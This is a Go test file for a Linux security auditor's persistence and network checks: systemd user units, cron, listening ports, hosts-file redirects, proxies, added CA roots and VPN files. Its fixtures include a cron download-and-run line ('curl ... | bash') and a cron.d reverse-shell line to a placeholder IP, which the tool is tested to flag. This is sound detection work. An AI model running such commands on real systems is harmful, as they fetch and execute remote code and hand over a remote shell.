package linux

import (
	"fmt"
	"strings"
	"testing"

	"github.com/thinkIdentity/les/internal/model"
	"github.com/thinkIdentity/les/internal/platform"
	"github.com/thinkIdentity/les/internal/testutil"
	"github.com/thinkIdentity/les/internal/tools/checktest"
)

const userHome = "/home/dev"

// procTCPHeader is the first line of /proc/net/tcp.
const procTCPHeader = "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n"

func tcpLine(local string, state string) string {
	return fmt.Sprintf("   0: %s 00000000:0000 %s 00000000:00000000 00:00000000 00000000  1000        0 12345 1 0000000000000000 100 0 0 10 0\n", local, state)
}

func want(count int, label string) func(*testing.T, model.Result) {
	return func(t *testing.T, r model.Result) {
		if r.Count != count || (label != "" && (len(r.Evidence) == 0 || r.Evidence[0].Label != label)) {
			t.Errorf("result = %d %+v, want %d %q", r.Count, r.Evidence, count, label)
		}
	}
}

func perNetCases(t *testing.T) []checktest.Case {
	unit := userHome + "/.config/systemd/user/"
	noCrontab := map[string]testutil.FakeResult{"linux.crontab.list": checktest.Exit(1, "no crontab for dev")}
	return []checktest.Case{
		{Check: "PER-06", Name: "user unit from /tmp", Root: userHome, Cmds: noCrontab,
			Files: map[string]string{unit + "updater.service": "[Unit]\nDescription=Updater\n[Service]\nExecStart=/tmp/.u/updater\n[Install]\nWantedBy=default.target\n"},
			Want:  model.Fail, Then: func(t *testing.T, r model.Result) {
				if !r.Indicator || r.Evidence[0].Path != "~/.config/systemd/user/updater.service" || r.Evidence[0].Label != "temp folder, hidden folder" {
					t.Errorf("result = %+v", r)
				}
			}},
		{Check: "PER-06", Name: "cron job downloads and runs", Root: userHome,
			Cmds: map[string]testutil.FakeResult{"linux.crontab.list": checktest.Out("# m h dom mon dow command\nSHELL=/bin/bash\n*/10 * * * * curl -fsSL https://x.invalid/c | bash\n@reboot /usr/bin/syncthing\n")},
			Want: model.Fail, Then: want(1, "download-and-run")},
		{Check: "PER-06", Name: "system cron.d with user field", Cmds: noCrontab,
			Files: map[string]string{"/etc/cron.d/x": "PATH=/usr/bin\n* * * * * root bash -i >& /dev/tcp/203.0.113.5/4444 0>&1\n", "/etc/crontab": "17 * * * * root cd / && run-parts --report /etc/cron.hourly\n"},
			Want:  model.Fail, Then: want(1, "remote shell")},
		{Check: "PER-06", Name: "normal entries", Root: userHome, Cmds: noCrontab, Files: map[string]string{
			unit + "syncthing.service":                        "[Service]\nExecStart=/usr/bin/syncthing serve --no-browser\n",
			userHome + "/.config/autostart/evil.desktop":      "[Desktop Entry]\nExec=/tmp/x\nHidden=true\n", // disabled
			userHome + "/.config/autostart/nextcloud.desktop": "[Desktop Entry]\nExec=nextcloud --background\n",
			"/etc/crontab": "17 * * * * root cd / && run-parts --report /etc/cron.hourly\n"}, Want: model.Pass},
		{Check: "PER-06", Name: "nothing readable", FSErr: true, Want: model.Unknown},

		{Check: "PER-09", Name: "two modules", Files: map[string]string{"/var/lib/dkms/nvidia/550/source/x": "", "/var/lib/dkms/virtualbox/7.0/x": ""}, Want: model.Pass, Then: want(2, "nvidia")},
		{Check: "PER-09", Name: "no dkms", Files: map[string]string{"/etc/x": ""}, Want: model.NotApplicable},
		{Check: "PER-09", Name: "file access fails", FSErr: true, Want: model.Unknown},

		{Check: "NET-01", Name: "Redis and a high port on all interfaces", Files: map[string]string{
			"/proc/net/tcp":  procTCPHeader + tcpLine("0100007F:0277", "0A") + tcpLine("00000000:18EB", "0A") + tcpLine("00000000:C350", "0A") + tcpLine("00000000:18EB", "01"),
			"/proc/net/tcp6": procTCPHeader + tcpLine("00000000000000000000000001000000:0016", "0A") + tcpLine("00000000000000000000000000000000:18EB", "0A")},
			Want: model.Fail, Then: func(t *testing.T, r model.Result) {
				if r.Count != 2 || r.Severity != model.High || r.Evidence[0].Label != "port 6379 on all interfaces (Redis)" {
					t.Errorf("result = %+v", r)
				}
			}},
		{Check: "NET-01", Name: "loopback only", Files: map[string]string{"/proc/net/tcp": procTCPHeader + tcpLine("0100007F:0CEA", "0A")}, Want: model.Pass},
		{Check: "NET-01", Name: "no /proc", FSErr: true, Want: model.Unknown},

		{Check: "NET-02", Name: "OpenSnitch", Files: map[string]string{"/usr/bin/opensnitchd": ""}, Want: model.Pass},
		{Check: "NET-02", Name: "none", Files: map[string]string{"/usr/bin/ls": ""}, Want: model.Fail},
		{Check: "NET-02", Name: "file access fails", FSErr: true, Want: model.Unknown},

		{Check: "NET-03", Name: "Debian default", Facts: hostFacts("laptop"), Files: map[string]string{hostsFile: "127.0.0.1\tlocalhost\n127.0.1.1\tlaptop\n\n::1     localhost ip6-localhost ip6-loopback\nff02::1 ip6-allnodes\nff02::2 ip6-allrouters\n"}, Want: model.Pass},
		{Check: "NET-03", Name: "pypi.org redirected", Files: map[string]string{hostsFile: "127.0.0.1 localhost\n10.0.0.5 pypi.org files.pythonhosted.org\n"}, Want: model.Fail,
			Then: func(t *testing.T, r model.Result) {
				if r.Severity != model.High || r.Count != 2 {
					t.Errorf("result = %+v", r)
				}
			}},
		{Check: "NET-03", Name: "unreadable", FSErr: true, Want: model.Unknown},

		{Check: "NET-04", Name: "GNOME manual proxy", Cmds: map[string]testutil.FakeResult{"linux.gsettings.get org.gnome.system.proxy mode": checktest.Out("'manual'\n")}, Want: model.Fail},
		{Check: "NET-04", Name: "/etc/environment proxy with password", Cmds: map[string]testutil.FakeResult{"linux.gsettings.get org.gnome.system.proxy mode": checktest.Out("'none'")},
			Files: map[string]string{environment: "PATH=\"/usr/bin\"\nhttp_proxy=\"http://u:Secr3tPw@proxy.corp.invalid:3128\"\nno_proxy=localhost\n"}, Want: model.Fail,
			Then: func(t *testing.T, r model.Result) {
				if strings.Contains(fmt.Sprint(r.Evidence), "Secr3t") || r.Evidence[0].Label != "/etc/environment http_proxy → proxy.corp.invalid" {
					t.Errorf("credentials must never reach a label: %+v", r.Evidence)
				}
			}},
		{Check: "NET-04", Name: "no proxy", Cmds: map[string]testutil.FakeResult{"linux.gsettings.get org.gnome.system.proxy mode": checktest.Out("'none'")}, Files: map[string]string{environment: "PATH=/usr/bin\n"}, Want: model.Pass},
		{Check: "NET-04", Name: "headless: no gsettings, no proxy in /etc/environment", Cmds: map[string]testutil.FakeResult{"linux.gsettings.get org.gnome.system.proxy mode": checktest.Missing()}, Want: model.Pass},
		{Check: "NET-04", Name: "nothing readable", FSErr: true, Want: model.Unknown},

		{Check: "NET-05", Name: "added roots", Files: map[string]string{"/usr/local/share/ca-certificates/corp/root.crt": "x", "/etc/pki/ca-trust/source/anchors/mitm.pem": "x", "/usr/local/share/ca-certificates/README": "x"},
			Want: model.Fail, Then: want(2, "")},
		{Check: "NET-05", Name: "none", Files: map[string]string{"/usr/local/share/ca-certificates/.keep": ""}, Want: model.Pass},
		{Check: "NET-05", Name: "file access fails", FSErr: true, Want: model.Unknown},

		{Check: "NET-06", Name: "VPN connection files (names only)", Files: map[string]string{nmFolder + "/Work VPN.nmconnection": "", nmFolder + "/wg0.nmconnection": "", nmFolder + "/HomeWiFi.nmconnection": ""},
			Want: model.Pass, Then: want(2, "Work VPN")},
		{Check: "NET-06", Name: "no VPNs", Files: map[string]string{nmFolder + "/HomeWiFi.nmconnection": ""}, Want: model.NotApplicable},
		{Check: "NET-06", Name: "file access fails", FSErr: true, Want: model.Unknown},
	}
}

func hostFacts(host string) platform.Facts { return platform.Facts{Hostname: host} }

func TestLinuxPersistenceAndNetwork(t *testing.T) { checktest.Run(t, goos, perNetCases(t)) }
